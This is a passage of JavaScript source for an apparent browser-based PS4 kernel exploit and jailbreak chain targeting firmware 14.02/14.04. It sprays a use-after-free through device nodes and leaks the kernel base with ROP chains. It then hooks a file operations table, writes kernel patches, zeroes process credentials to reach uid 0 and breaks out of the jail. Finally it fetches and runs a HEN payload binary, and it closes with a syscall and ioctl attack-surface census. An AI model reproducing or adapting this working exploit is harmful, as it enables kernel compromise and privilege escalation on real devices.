    if (!cloneOk) {
      say("[preflight] /dev/dipsw refused -- running device probe to find alternative UAF source");
      
      const probes = [
        "/dev/dipsw",
        "/dev/crypto",
        "/dev/nvhost-ctrl",
        "/dev/gc",
        "/dev/hmd_cmd",
        "/dev/hmd_snsr",
        "/dev/icc_power",
        "/dev/icc_configuration",
        "/dev/uart_icc",
        "/dev/sbl_srv",
        "/dev/dmem0",
        "/dev/dmem1",
        "/dev/dmem2",
        "/dev/null",
        "/dev/zero",
        "/dev/random",
        "/dev/urandom",
        "/dev/console",
        "/dev/dce",
        "/dev/hdmi",
        "/dev/camera",
        "/dev/syscon",
        "/dev/acpi",
        "/dev/pfskey",
        "/dev/rng",
        "/dev/srtc",
        "/dev/notification_server",
        "/dev/bluetooth",
        
        "/dev/zlib", "/dev/luke", "/dev/bt", "/dev/mbus",
        "/dev/mbus_av", "/dev/ctrlp", "/dev/auditpipe",
        "/dev/evtr", "/dev/mpath", "/dev/cayman",
      ];
      const ok = [], refused = [];
      for (let pi = 0; pi < probes.length; pi++) {
        const pfd = sc(S.open, cstr(probes[pi]).at, 0).i32;
        if (pfd >= 0) { ok.push(probes[pi]); sc(S.close, pfd); }
        else { refused.push(probes[pi] + ":e" + host().errno()); }
      }
      say("[devprobe] OPEN:    " + (ok.length ? ok.join("  ") : "(none)"));
      say("[devprobe] REFUSED: " + refused.slice(0, 10).join("  "));
      if (refused.length > 10) say("[devprobe] REFUSED(cont): " + refused.slice(10).join("  "));
      if (!is1404) {
        say("[preflight] /dev/dipsw refused -- cannot continue until alternative spray is wired in");
        return false;
      }
      if (_kqDevice) {
        say("[preflight] 14.04: using device " + _kqDevice + " for UAF (kqfilter confirmed)");
      } else {
        say("[preflight] 14.04: no kqfilter device found — pipe fallback (spray will likely miss)");
      }
    }
  }
  

  const shot = shooter(gad);
  const hostPage = plus(libc, HOST.page), hostFree = plus(libc, HOST.free);

  let kbase = STATE.base;
  if (kbase) {
    say("[1] base " + text(kbase) + ", carried over from this boot");
  } else {
    const win = alloc(TUNE.window + 16);
    wipe(win, TUNE.window + 16);

    const r = shot.take(function (c) {
      c.gad("rcx"); c.num(14); c.gad("shr"); c.gad("shl");
      c.grab(win.at, TUNE.window);
    });

    const at = function (off) { return qAt(win, off); };

    let found = null;
    for (let off = 0; off <= TUNE.window - 0x20; off += 8) {
      const a = at(off);
      if (a.hi === 0xffffffff) {
        const b = at(off + 8), c2 = at(off + 0x10), d = at(off + 0x18);
        if (b.hi === 0xffffffff && c2.hi === 0xffffffff && d.hi === 0xffffffff
            && ((b.low - a.low) >>> 0) === 0x20
            && ((c2.low - a.low) >>> 0) === 0x40
            && ((d.low - a.low) >>> 0) === 0x50) { found = a; break; }
      }
    }

    let voted = null;
    {
      const mark = K.anchor % 0x4000, tally = {};
      for (let off = 0; off <= TUNE.window - 8; off += 8) {
        const a = at(off);
        if (a.hi === 0xffffffff && a.low !== 0xffffffff && a.low % 0x4000 === mark) {
          const b = (a.low - K.anchor) >>> 0;
          if (b % 0x4000 === 0) tally[b] = (tally[b] || 0) + 1;
        }
      }
      let best = null, top = 0, second = 0;
      for (const b in tally) {
        const n = tally[b];
        if (n > top) { second = top; best = Number(b); top = n; }
        else if (n > second) second = n;
      }
      if (best !== null && top > second) voted = v(best + K.anchor, 0xffffffff);
    }

    if (found && voted && !same(found, voted)) {
      say("[1] the two readings disagree: " + text(found) + " against " + text(voted)
          + " -- stopping here");
      return false;
    }
    found = found || voted;
    if (found && ((found.low - K.anchor) >>> 0) % 0x4000 !== 0) {
      const rem = ((found.low - K.anchor) >>> 0) % 0x4000;
      const delta = rem <= 0x2000 ? rem : -(0x4000 - rem);
      const oldA = K.anchor;
      K.anchor += delta;
      say("[1] anchor grid-shifted " + delta + ": 0x" + oldA.toString(16) + " -> 0x" + K.anchor.toString(16));
    }

    say("[1] leak: queue=" + r + " sprays=" + shot.sprayed + " anchor="
        + (found ? text(found) : "missed")
        + ((found && voted && same(found, voted)) ? " (both readings agree)" : ""));
    if (!found) {
      if (r === null && shot.sprayed === 0) {
        say("    no free apm unit left -- why: " + (shot.why || "unknown"));
        say("    if why=clone-refused: /dev/dipsw not available on this fw/boot");
        say("    if why=second/third open refused: dipsw multi-open limit hit (try again)");
      } else {
        say("    the spray did not take");
        STATE.retry = true;
      }
      return false;
    }
    kbase = plus(found, -K.anchor);
    STATE.base = kbase;
    say("    base " + text(kbase));
  }

  {
    const SCAN_WIN = 0x1000;
    const SCAN_PRE = 0x200;
    const scanBuf = alloc(SCAN_WIN + 16);
    wipe(scanBuf, SCAN_WIN + 16);
    const scanRef = alloc(16);
    pokeAt(scanRef, 0, plus(kbase, K.swap_rbp - SCAN_PRE));

    const scanR = shot.take(function (c) {
      c.load_rax(scanRef.at);
      c.grab(scanBuf.at, SCAN_WIN);
    }, 0x400);

    say("[1b] gadget scan: " + (scanR === null ? ("null -- " + shot.why) : ("chain=" + scanR)));

    if (ran(scanR)) {
      const sb = rdbuf(scanBuf.at, SCAN_WIN);
      let hit = -1;
      for (let i = 0; i < SCAN_WIN - 2; i++) {
        if (sb[i] === 0x4E && sb[i + 1] === 0x95 && sb[i + 2] === 0xC3) { hit = i; break; }
      }
      if (hit >= 0) {
        const realRVA = K.swap_rbp - SCAN_PRE + hit;
        const delta = realRVA - K.swap_rbp;
        say("[1b] swap_rbp at scan+" + hit + " rva=0x" + realRVA.toString(16)
            + (delta !== 0 ? (" (shifted " + delta + ")") : " (same)"));
        K.swap_rbp = realRVA;
      } else {
        say("[1b] swap_rbp 4e95c3 not in window -- using original, expect crash");
      }
    } else {
      say("[1b] scan shot missed -- using original K.swap_rbp");
    }
  }

  const kat = function (rva) { return plus(kbase, rva); };

  let probe = -1, node = null;
  for (let i = 0; i < PROBE_NODES.length && probe < 0; i++) {
    probe = sc(S.open, cstr(PROBE_NODES[i]).at, 0).i32;
    if (probe >= 0) node = PROBE_NODES[i];
  }
  if (probe < 0) { say("[2] no device node opened for the probe descriptor"); return false; }

  for (let off = 0; off <= HOST.last - HOST.free - 4; off += 4) {
    if (rd4(plus(hostFree, off)) !== 0) {
      say("[2] the spare room behind libc is occupied -- nothing written");
      return false;
    }
  }
  say("[2] probe fd " + probe + " on " + node + ", " + (HOST.last - HOST.free)
      + " bytes of spare room behind libc");

  let reach = TUNE.entries;
  if (MAPS) {
    for (let i = 0; i < MAPS.length; i++) {
      const a0 = MAPS[i][0], b0 = MAPS[i][1];
      const above = a0.hi < hostPage.hi || (a0.hi === hostPage.hi && a0.low <= hostPage.low);
      const below = hostPage.hi < b0.hi || (hostPage.hi === b0.hi && hostPage.low < b0.low);
      if (above && below) { reach = Math.min(TUNE.entries, i + 2); break; }
    }
  }
  say("[3a] walking " + reach + " of " + TUNE.entries + " entries"
      + (MAPS ? (", " + MAPS.length + " mapped") : ""));

  const note = alloc(128), ftab = alloc(0x100);
  const maps = alloc(TUNE.entries * TUNE.stride + 0x100);
  wipe(note, 128); wipe(ftab, 0x100); wipe(maps, TUNE.entries * TUNE.stride);

  const merged = ((ctx.params && ctx.params.get("shots")) || "3") === "3";

  const walkLoop = function (c) {
    for (let k = 0; k < reach; k++) {
      const src = c.grab(plus(maps.at, k * TUNE.stride), TUNE.stride);
      c.load_rax(c.where(src));
      c.gad("load8");
    }
  };

  const r2 = shot.take(function (c) {
    c.slot(kat(K.swap_rbp));
    c.save_rax(note.at);
    c.slot(kat(K.swap_rbp));
    c.load_rax(note.at);
    c.follow(0);
    c.follow(-0x148);
    c.save_rax(plus(note.at, 8));
    c.gad("load8");
    c.save_rax(plus(note.at, 16));
    c.follow(0x48);
    c.follow(0);
    c.follow(probe * 8);
    c.save_rax(plus(note.at, 40));
    c.gad("load8");
    c.save_rax(plus(note.at, 48));
    c.grab(ftab.at, 0x58);

    if (merged) {
      c.load_rax(plus(note.at, 16));
      c.follow(0x168);
      c.gad("load8");
      walkLoop(c);
    }
  }, merged ? 0x1000 + reach * 0x100 : 0x1000);

  const file = qAt(note, 40), ops = qAt(note, 48);
  say("[3] chain=" + (r2 === null ? ("null -- " + shot.why) : r2) + " file=" + text(file) + " ops=" + text(ops));
  if (!inHeap(file) || !inText(ops)) {
    say("    handles implausible -- nothing written"); STATE.retry = true; return false;
  }

  let sane = 0;
  for (let k = 0; k < 10; k++) if (inText(qAt(ftab, k * 8))) sane++;
  if (sane < 6) { say("    operation table unusable, " + sane + " of 10"); return false; }

  let r2b = -1;
  if (!merged) {
    r2b = shot.take(function (c) {
      c.slot(kat(K.swap_rbp));
      c.save_rax(note.at);
      c.slot(kat(K.swap_rbp));
      c.load_rax(note.at);
      c.follow(0);
      c.follow(-0x148);
      c.gad("load8");
      c.follow(0x168);
      c.gad("load8");
      walkLoop(c);
    }, 0x1000 + reach * 0x100);
    say("[3b] address space walked, chain="
        + (r2b === null ? ("null -- " + shot.why) : r2b));
    if (!ran(r2b)) {
      say("    the chain did not run -- the hole was refilled with a real object");
      STATE.retry = true;
      return false;
    }
  }

  let hit = null, walked = 0;
  for (let k = 0; k < reach; k++) {
    const from = qAt(maps, k * TUNE.stride + 0x20);
    const upto = qAt(maps, k * TUNE.stride + 0x28);
    if (from.low === 0 && from.hi === 0 && upto.low === 0 && upto.hi === 0) break;
    if (upto.hi - from.hi > 0x100) break;
    walked = k + 1;
    const above = from.hi < hostPage.hi || (from.hi === hostPage.hi && from.low <= hostPage.low);
    const below = hostPage.hi < upto.hi || (hostPage.hi === upto.hi && hostPage.low < upto.low);
    if (above && below) { hit = k; break; }
  }
  if (hit === null) { say("[4] no mapping covers the host page, " + walked + " walked"); return false; }
  if (hit === 0) { say("[4] the host page is the first mapping -- cannot address it"); return false; }

  const rights = maps.dv.getUint32(hit * TUNE.stride + 0x5c, true);
  const locked = maps.dv.getUint32(hit * TUNE.stride + 0x88, true);
  const here = qAt(maps, (hit - 1) * TUNE.stride + 0x08);
  const now = rights % 256, ceiling = Math.floor(rights / 256) % 256;

  say("[4] mapping " + hit + " at " + text(here) + " rights=0x" + now.toString(16)
      + " ceiling=0x" + ceiling.toString(16));
  if (locked % 2 === 1 || !inHeap(here) || now === 0 || ceiling === 0
      || Math.floor(now / 4) % 2 !== 1) {
    say("    not the mapping we want -- nothing written"); return false;
  }

  let widened = rights;
  if (Math.floor(widened / 0x200) % 2 === 0) widened += 0x200;

  const wRights = alloc(16); wRights.dv.setUint32(0, widened >>> 0, true);
  const wTable = alloc(16); pokeAt(wTable, 0, ftab.at);
  pokeAt(ftab, 0x18, hostFree);

  const r3 = shot.take(function (c) {
    c.put(plus(here, 0x5c), wRights.at, 4);
    c.put(plus(file, 0x08), wTable.at, 8);
  });
  say("[5] widen and hook: " + (r3 === null ? ("null -- " + shot.why) : r3));
  if (!ran(r3)) { say("    chain did not run -- kernel untouched"); STATE.retry = true; return false; }

  if (sc(S.mprotect, hostPage, 0x1000, 7).i32 !== 0) {
    say("    page did not turn writable -- not calling into it"); return false;
  }
  const boot = unhex(BOOTSTRAP);
  if (K.anchor === 0xe6c30) {
    for (let bi = 0; bi < boot.length - 6; bi++) {
      if (boot[bi] === 0xc6 && boot[bi+1] === 0x81 && boot[bi+3] === 0xaa
          && boot[bi+4] === 0x1f && boot[bi+5] === 0x00 && boot[bi+6] === 0x37) {
        boot[bi+3] = 0xae;
        say("[5b] bootstrap fixup: offset byte at +" + bi + " shifted aa->ae (+0x400)");
      }
    }
  }

  wrbuf(hostFree, boot);
  if (!sameBytes(rdbuf(hostFree, boot.length), boot)) {
    say("    bootstrap did not stick"); return false;
  }

  const m1 = sc(S.mmap, 0, 0x4000, 3, 0x1002, -1, 0);
  const before = sc(S.mprotect, v(m1.lo, m1.hi), 0x4000, 7).i32;
  sc(S.ioctl, probe, 0xC0000000 + (8 * 0x10000) + (97 * 0x100) + 1, alloc(64).at);
  const m2 = sc(S.mmap, 0, 0x4000, 3, 0x1002, -1, 0);
  const after = sc(S.mprotect, v(m2.lo, m2.hi), 0x4000, 7).i32;

  const k = openRing0(hostFree);
  const thread = (before !== 0 && after === 0) ? k.thread() : null;
  const gated = thread !== null && inHeap(thread);

  if (!(gated && k.write_v(plus(file, 0x08), ops))) {
    const wOld = alloc(16); pokeAt(wOld, 0, ops);
    shot.take(function (c) { c.put(plus(file, 0x08), wOld.at, 8); });
  }
  sc(S.close, probe);

  if (before === 0 || after !== 0) {
    say("[6] kernel unchanged, rwx " + before + " before and " + after + " after -- "
        + shot.fired + " shots used");
    return false;
  }
  say("[6] kernel patched, rwx is open -- " + shot.fired + " shots used");

  if (!gated) { say("[7] the gate did not answer"); return false; }
  const base2 = k.base();
  if (!base2 || !same(base2, kbase)) {
    say("[7] the gate reports " + (base2 ? text(base2) : "nothing")
        + ", the leak said " + text(kbase));
    return false;
  }
  say("[7] gate is live, thread " + text(thread));

  const failOut = function (why) {
    say(why);
    try {
      const p0 = k.read_v(plus(thread, 0x08));
      const f0 = p0 && k.read_v(plus(p0, 0x48));
      const o0 = f0 && k.read_v(f0);
      if (o0 && inHeap(o0)
          && teardown(k, kbase, o0, shot.devs, shot.queues, hostFree))
        say("handles defused after the failure -- this page may close");
      else
        say("the handles are NOT defused -- do not close this page, cold boot instead");
    } catch (e) {
      say("teardown threw: " + ((e && e.message) || e));
    }
    return false;
  };

  
  
  
  let originalSites = 0, alreadySites = 0;
  for (let i = 0; i < PATCHES.length; i++) {
    const off = PATCHES[i][0];
    const next = unhex(PATCHES[i][1]);
    const orig = unhex(PATCHES[i][3]);
    const cur = k.read(kat(off), orig.length);
    if (cur && sameBytes(cur, orig)) { originalSites++; continue; }
    if (cur && sameBytes(cur, next)) { alreadySites++; continue; }
    say("[7b] BLOCKED " + PATCHES[i][2] + " at 0x" + off.toString(16)
        + " read=" + (cur ? Array.from(cur).map(x => x.toString(16).padStart(2, "0")).join("") : "unreadable")
        + " expected=" + PATCHES[i][3] + " or " + PATCHES[i][1]);
    return failOut("[7b] kernel signature mismatch (fw=" + (is1404 ? "14.04" : "14.02") + ") -- NO kernel patch pass run");
  }
  say("[7b] kernel patch preflight PASS (" + (is1404 ? "14.04-verified" : "14.02") + "): " + originalSites
      + " original, " + alreadySites + " already matching; no heuristic offsets used");

  if (!k.apply(kbase, PATCHES)) { return failOut("[8] the patch pass did not return"); }
  let done = 0, failed = null;
  for (let i = 0; i < PATCHES.length; i++) {
    const bytes = unhex(PATCHES[i][1]);
    const got = k.read(kat(PATCHES[i][0]), bytes.length);
    if (got && sameBytes(got, bytes)) done++; else failed = failed || PATCHES[i][2];
  }
  say("[8] " + done + " of " + PATCHES.length + " kernel patches in place"
      + (failed ? (" -- first missing: " + failed) : ""));
  if (done < PATCHES.length) { return failOut("     refusing to go on with a half patched kernel"); }

  const proc = k.read_v(plus(thread, 0x08));
  const fdt = proc && k.read_v(plus(proc, 0x48));
  const ofs = fdt && k.read_v(fdt);
  if (!ofs || !inHeap(ofs)) { return failOut("[9] descriptor table unreadable"); }

  const ucred = proc && k.read_v(plus(proc, 0x40));
  if (!ucred || !inHeap(ucred)) { return failOut("[9] no credentials"); }

  const z4 = new Uint8Array([0, 0, 0, 0]);
  const offs = [0x04, 0x08, 0x0c, 0x14];
  for (let i = 0; i < offs.length; i++) k.write(plus(ucred, offs[i]), z4);
  k.write(plus(ucred, 0x10), new Uint8Array([1, 0, 0, 0]));

  const prison0 = k.read_v(kat(K.prison0));
  if (!prison0 || !inText(prison0)) {
    return failOut(
      "[9] prison0 pointer is " + (prison0 ? text(prison0) : "unreadable")
        + " -- not touching credentials",
    );
  }
  k.write_v(plus(ucred, 0x30), prison0);
  const caps = new Uint8Array(16); caps.fill(0xff);
  k.write(plus(ucred, 0x60), caps);

  const rootvnode = k.read_v(kat(K.rootvnode));
  if (!rootvnode || !inHeap(rootvnode)) { return failOut("[9] rootvnode is not set"); }
  k.write_v(plus(fdt, 0x10), rootvnode);
  k.write_v(plus(fdt, 0x18), rootvnode);

  if (sc(S.getuid).i32 !== 0) { return failOut("[9] still not root"); }
  say("[9] jailbroken, uid 0");

  const iface = {
    base: kbase,
    curproc: proc,
    curproc_fd: fdt,
    curproc_ofiles: ofs,
    thread: thread,
    read: function (at, len) {
      const out = new Uint8Array(len);
      let got = 0;
      while (got < len) {
        const n = Math.min(len - got, STAGE_MAX);
        const s = k.read(plus(at, got), n);
        if (!s) return null;
        out.set(s, got); got += n;
      }
      return out;
    },
    write: function (at, bytes) {
      let done2 = 0;
      while (done2 < bytes.length) {
        const n = Math.min(bytes.length - done2, STAGE_MAX);
        if (!k.write(plus(at, done2), bytes.subarray(done2, done2 + n))) return false;
        done2 += n;
      }
      return true;
    },
    read8: function (at) { return k.read_v(at); },
    write8: function (at, q) { return k.write_v(at, q); },
    data_base: kbase,
  };

  iface.devs = shot.devs;
  iface.queues = shot.queues;
  if (ctx.state) ctx.state.afterglow = iface;

  say("[10] kernel interface is live -- " + shot.devs.length + " handles held open");

  iface.defused = teardown(k, kbase, ofs, shot.devs, shot.queues, hostFree);
  say(iface.defused
      ? "handles defused -- this page may close"
      : "the handles are NOT defused -- do not let this page close");

  
  

  
  const payloadFile = is1404 ? "hen1404.bin" : "hen1402_184.bin";
  say("[p] Attempting ps4-hen raw payload (" + payloadFile + ") for fw " + (is1404 ? "14.04" : "14.02"));
  try {
    iface.payload = await loadPayload(payloadFile);
    if (is1404 && !iface.payload) {
      say("[p] hen1404.bin load failed, retrying with hen1402_184.bin on 14.04 hw");
      iface.payload = await loadPayload("hen1402_184.bin");
    }
  } catch (e) {
    say("[p] Error starting HEN thread: " + (e && e.message));
    iface.payload = false;
  }
  if (!iface.payload) {
    say("[p] HEN thread failed to start; no success reported");
    return false;
  }
  say("[p] HEN thread created; HEN initialization NOT verified");
  say("  Kernel patch readback: " + done + "/" + PATCHES.length + " (not semantic validation)");
  say("  THIS IS AN EXPERIMENTAL " + (is1404 ? "14.04" : "14.02") + " TEST, NOT CONFIRMED SUCCESS");
  return iface;
}

async function fetchBytes(url, tag) {
  try {
    const r = await fetch(url + (url.indexOf("?") < 0 ? "?" : "&") + "_=" + Date.now());
    if (!r.ok) { say("[" + tag + "] " + url + " HTTP " + r.status); return null; }
    return new Uint8Array(await r.arrayBuffer());
  } catch (e) {
    say("[" + tag + "] " + url + " unreachable: " + (e && e.message));
    return null;
  }
}

async function loadPayload(url, vorab) {
  const c = host();
  let blob = vorab || null;
  if (blob === null) {
    blob = await fetchBytes(url, "p");
    if (blob === null) return false;
  }

  if (!blob.length) { say("[p] " + url + " is empty"); return false; }
  
  if (url === "hen1402_184.bin" && !_is1404 && blob.length !== 764096) {
    say("[p] hen1402_184.bin wrong length " + blob.length + " (expected 764096), stopping");
    return false;
  }
  if (blob[0] !== 0xe9) {
    say("[p] " + url + " does not start with a jmp -- not a raw payload, refusing");
    return false;
  }

  const size = (blob.length + 0x3fff) & ~0x3fff;
  const m = sc(S.mmap, 0, size, 3, 0x1002, -1, 0);
  const entry = v(m.lo, m.hi);
  if (m.i32 === -1 || (entry.hi >>> 0) === 0) {
    say("[p] mmap failed, errno " + c.errno()); return false;
  }
  
  for (let o = 0; o < size; o += 0x1000) wr4(plus(entry, o), 0);
  if (sc(S.mprotect, entry, size, 7).i32 !== 0) {
    say("[p] mprotect rwx failed, errno " + c.errno()); return false;
  }
  codeAt(entry, 0).hex("c3");
  const probe = c.callAddr(entry, []);
  if (probe === undefined || probe === null) {
    say("[p] entry page does not execute in ring 3 -- stopping"); return false;
  }
  say("[p] entry page executes in ring 3, loading payload");

  for (let o = 0; o < blob.length; o += 8) {
    let lo = 0, hi = 0;
    for (let k = 0; k < 4; k++) lo |= (blob[o + k] || 0) << (8 * k);
    for (let k = 0; k < 4; k++) hi |= (blob[o + 4 + k] || 0) << (8 * k);
    c.p.write8(plus(entry, o), v(lo >>> 0, hi >>> 0));
  }
  for (let o = 0; o < blob.length; o += 8) {
    let lo = 0, hi = 0;
    for (let k = 0; k < 4; k++) lo |= (blob[o + k] || 0) << (8 * k);
    for (let k = 0; k < 4; k++) hi |= (blob[o + 4 + k] || 0) << (8 * k);
    const q = c.p.read8(plus(entry, o));
    if ((q.low >>> 0) !== (lo >>> 0) || (q.hi >>> 0) !== (hi >>> 0)) {
      say("[p] copy mismatch at 0x" + o.toString(16)); return false;
    }
  }
  
  
  
  say("[p] HEN payload (" + url + ") copied byte-for-byte; starting raw-payload thread");

  const SLOT_1352 = 0x3cb9c00;
  const slot = (c.off && c.off.wk___imp_pthread_create !== undefined)
    ? c.off.wk___imp_pthread_create : SLOT_1352;
  if (!c.webkitBase || !c.libkernelBase) {
    say("[p] no module bases -- payload sits loaded at " + text(entry) + ", not started");
    return false;
  }
  const fnr = c.p.read8(c.webkitBase.add32(slot));
  const fn = v(fnr.low, fnr.hi);
  const d = (fn.hi - (c.libkernelBase.hi >>> 0)) * LOW + (fn.low - (c.libkernelBase.low >>> 0));
  if ((fn.hi >>> 0) !== (c.libkernelBase.hi >>> 0) || d <= 0 || d > 0x400000) {
    say("[p] slot +0x" + slot.toString(16) + " holds " + text(fn)
        + ", not inside libkernel " + text(c.libkernelBase) + " -- not calling it");
    return false;
  }
  say("[p] pthread_create at " + text(fn) + " = libkernel +0x" + d.toString(16));

  const thr = alloc(8);
  thr.u8.fill(0);
  const rc = c.callAddr(fn, [thr.at, 0, entry, 0]).i32;
  const handle = qAt(thr, 0);
  const started = rc === 0 && (handle.hi >>> 0) > 0;
  say("[p] " + blob.length + " bytes at " + text(entry) + ", thread rc=" + rc
      + (started ? " -- running" : " -- did NOT start"));
  return started;
}

export async function runAfterglow(ctx, opts) {
  const max = (opts && opts.tries) || 8;
  for (let n = 1; n <= max; n++) {
    const r = await attempt(ctx, opts);
    if (r) return r;
    if (!STATE.retry) return false;
    if (n === max) { say("gave up after " + n + " attempts"); return false; }
    say("attempt " + n + " fell short -- going again");
    await new Promise(function (ok) { setTimeout(ok, 400); });
  }
  return false;
}
// ==== link tester: weak-link census =========================================
// Zero writes. Maps the answer surface the kernel exposes to this process:
// device nodes, open/ioctl answers, the custom syscall families, kqueue,
// socket, sysctl name reads and the blockpool pair. Anything that answers
// outside the expected errno set prints as WEAK and is repeated in the tail.
export function linkScan(ctx) {
  STATE.ctx = ctx;
  const NO = { 1: 1, 2: 1, 12: 1, 13: 1, 16: 1, 17: 1, 19: 1, 20: 1, 22: 1, 25: 1, 78: 1 };
  const IDS = [5, 6, 54, 92, 97, 100, 104, 165, 196, 202, 362, 363, 533, 542, 568, 570, 591, 594, 629, 652, 653, 654, 655, 657];
  const weak = [];
  const live = [];
  const names = [];
  let seen = 0, opened = 0;

  function cenErr(rv) {
    let e = 0;
    try { e = host().errno() | 0; } catch (x) {}
    if (rv < 0 && e <= 0) e = -rv;
    return e;
  }
  function weakLine(tag, rv, e, extra) {
    const isWeak = (rv >= 0) || !NO[e];
    say("[cen] " + tag + (extra ? " " + extra : "") + " ret=" + rv + " e=" + e
        + (isWeak ? " <== ANSWER" : ""));
    if (isWeak) weak.push(tag + (extra ? " " + extra : "") + " rv=" + rv + " e=" + e);
    return isWeak;
  }
  function famLine(tag, rv, e, extra) {
    const bad = rv < 0 && !NO[e];
    say("[shp] " + tag + (extra ? " " + extra : "") + " ret=" + rv + " e=" + e
        + (rv >= 0 ? " live" : (bad ? " <== OFF-SCRIPT" : "")));
    if (rv >= 0) live.push(tag);
    if (bad) weak.push(tag + (extra ? " " + extra : "") + " rv=" + rv + " e=" + e);
  }

  say("=== LINK TESTER (census) ===");

  // wide dual-encoding stub scan; stash into STATE.stubs so sc() can use them
  const base = ctx.libkernelBase;
  let hits = 0;
  for (let o = 0; o + 8 <= 0x80000; o += 4) {
    const q = ctx.p.read8(base.add32(o));
    const low = q.low >>> 0, hi = q.hi >>> 0;
    const b0 = low & 0xff, b1 = (low >>> 8) & 0xff, b2 = (low >>> 16) & 0xff, b3 = low >>> 24;
    const c0 = hi & 0xff, c1 = (hi >>> 8) & 0xff, c2 = (hi >>> 16) & 0xff;
    let id = -1;
    if (b0 === 0xb8 && c1 === 0x0f && c2 === 0x05) {
      id = (b1 | (b2 << 8) | (b3 << 16) | (c0 << 24)) >>> 0;
    } else if (b0 === 0x48 && b1 === 0xc7 && b2 === 0xc0) {
      id = (b3 | (c0 << 8) | (c1 << 16) | (c2 << 24)) >>> 0;
    }
    if (id < 0) continue;
    hits++;
    if (!STATE.stubs[id]) STATE.stubs[id] = base.add32(o);
  }
  say("[cen] libkernel stubs scanned=" + hits);
  say("[cen] stubs " + IDS.map(function (n) { return n + ":" + (stubFor(n) ? "y" : "n"); }).join(" "));

  const has = function (n) { return !!stubFor(n); };

  // ---- /dev listing -------------------------------------------------------
  let ld = has(S.open) ? sc(S.open, cstr("/dev").at, 0x20000).i32 : -1;
  if (has(S.open) && ld < 0) {
    const e0 = cenErr(ld);
    ld = sc(S.open, cstr("/dev").at, 0).i32;
    say("[cen] /dev O_DIRECTORY e=" + e0 + " plain open fd=" + ld + " e=" + (ld < 0 ? cenErr(ld) : 0));
  } else if (ld >= 0) {
    say("[cen] /dev dir fd=" + ld);
  }

  if (ld >= 0 && has(196)) {
    const db = alloc(0x2000), bs = alloc(8);
    for (let r = 0; r < 6; r++) {
      wipe(bs, 8); wipe(db, 0x2000);
      const rv = sc(196, ld, db.at, 0x2000, bs.at).i32;
      if (rv <= 0) { say("[cen] getdirentries r" + r + " ret=" + rv + " e=" + cenErr(rv)); break; }
      let o = 0, added = 0;
      while (o + 12 <= rv) {
        let rec = 0, nm = "";
        const a1 = db.dv.getUint16(o + 4, true), a2 = db.u8[o + 7];
        if (a1 >= 8 && o + a1 <= rv && a2 > 0 && a2 < a1 - 7) {
          nm = "";
          for (let i = 0; i < a2; i++) nm += String.fromCharCode(db.u8[o + 8 + i]);
          if (/^[A-Za-z0-9._-]+$/.test(nm)) rec = a1;
        }
        if (!rec) {
          const b1n = db.dv.getUint16(o + 8, true), b2n = db.u8[o + 11];
          nm = "";
          if (b1n >= 12 && o + b1n <= rv && b2n > 0 && b2n < b1n - 11) {
            for (let i = 0; i < b2n; i++) nm += String.fromCharCode(db.u8[o + 12 + i]);
            if (/^[A-Za-z0-9._-]+$/.test(nm)) rec = b1n;
          }
        }
        if (!rec) { o += 4; continue; }
        if (nm !== "." && nm !== ".." && names.indexOf(nm) < 0) { names.push(nm); added++; }
        o += rec;
      }
      if (!added) {
        let hex = "";
        for (let i = 0; i < 64 && i < rv; i++) hex += ("0" + db.u8[i].toString(16)).slice(-2);
        say("[cen] dirent r" + r + " unparsed, first 64B=[" + hex + "]");
        break;
      }
      say("[cen] getdirentries r" + r + " ret=" + rv + " names+" + added + " total=" + names.length);
    }
    sc(S.close, ld);
  } else if (ld >= 0) {
    say("[cen] getdirentries(196) no-stub - fallback list");
    sc(S.close, ld);
  }

  if (!names.length) {
    const fall = ["dem0","dmem0","dce","dipsw","apm","apm0","chicken","klog","uart0","uart1","tty0","null","zero","random","urandom","camera0","cam0","scesabot","sbl_srv","hmd0","pad0","syscon","icc","icc0","dusb0","flash0","msd0","devctl","devstat","ptmx"];
    for (let i = 0; i < fall.length; i++) names.push(fall[i]);
    say("[cen] /dev unreadable - curated list of " + names.length);
  } else {
    say("[cen] /dev has " + names.length + ": " + names.slice(0, 44).join(" "));
  }

  // ---- open + ioctl answer map -------------------------------------------
  const codes = [0, 0x8004667e, 0x4004667f, 0x40087468, 0xc010a406, 0xc028a401];
  for (let i = 0; i < names.length && i < 64; i++) {
    const dn = names[i];
    seen++;
    const fd = sc(S.open, cstr("/dev/" + dn).at, 0).i32;
    if (fd < 0) { say("[cen] /dev/" + dn + " open=NO e=" + cenErr(fd)); continue; }
    opened++;
    say("[cen] /dev/" + dn + " open=YES fd=" + fd);
    const ib = alloc(64);
    for (let ci = 0; ci < codes.length; ci++) {
      wipe(ib, 64);
      const irv = sc(S.ioctl, fd, codes[ci], ib.at).i32;
      weakLine("/dev/" + dn + " ioctl", irv, cenErr(irv), "0x" + (codes[ci] >>> 0).toString(16));
    }
    sc(S.close, fd);
  }

  // ---- custom syscall families -------------------------------------------
  if (has(92)) {
    const b = alloc(0x40);
    const ops = [7, 8, 11, 12, 13];
    for (let i = 0; i < ops.length; i++) {
      wipe(b, 0x40);
      const rv = sc(92, 0, ops[i], b.at, 0, 0, 0).i32;
      weakLine("92 op" + ops[i], rv, cenErr(rv), "ptr=buf");
    }
  }
  if (has(100)) {
    for (let op = 0; op <= 2; op++) {
      const rv = sc(100, op, 0, 0, 0, 0, 0).i32;
      weakLine("100 op" + op, rv, cenErr(rv), "arg=0");
    }
  }
  if (has(165)) {
    const b = alloc(0x40);
    for (let op = 3; op <= 10; op++) {
      wipe(b, 0x40);
      const rv = sc(165, op, b.at, 0, 0, 0, 0).i32;
      weakLine("165 op" + op, rv, cenErr(rv), "ptr=buf");
    }
  }
  if (has(568)) {
    const s = alloc(0x20), a = alloc(0x100);
    for (let sel = 0; sel <= 3; sel++) {
      wipe(s, 0x20); wipe(a, 0x100);
      const rv = sc(568, s.at, sel, a.at, 0, 0, 0).i32;
      weakLine("568 sel" + sel, rv, cenErr(rv), "cnt=0");
    }
  }
  if (has(652)) {
    const fd = sc(S.open, cstr("/dev/null").at, 0).i32;
    if (fd < 0) {
      weakLine("652 nullfd", fd, cenErr(fd), "no-open");
    } else {
      const rv = sc(652, fd, 0, 0, 0, 0, 0).i32;
      weakLine("652 nullfd", rv, cenErr(rv), "fd=" + fd);
      sc(S.close, fd);
    }
  }

  // ---- neutral family: live is expected, not weak ------------------------
  {
    const pf = alloc(8), kv = alloc(64);
    const rvp = has(S.pipe2) ? sc(S.pipe2, pf.at, 0).i32 : -1;
    const f0 = pf.dv.getUint32(0, true), f1 = pf.dv.getUint32(4, true);
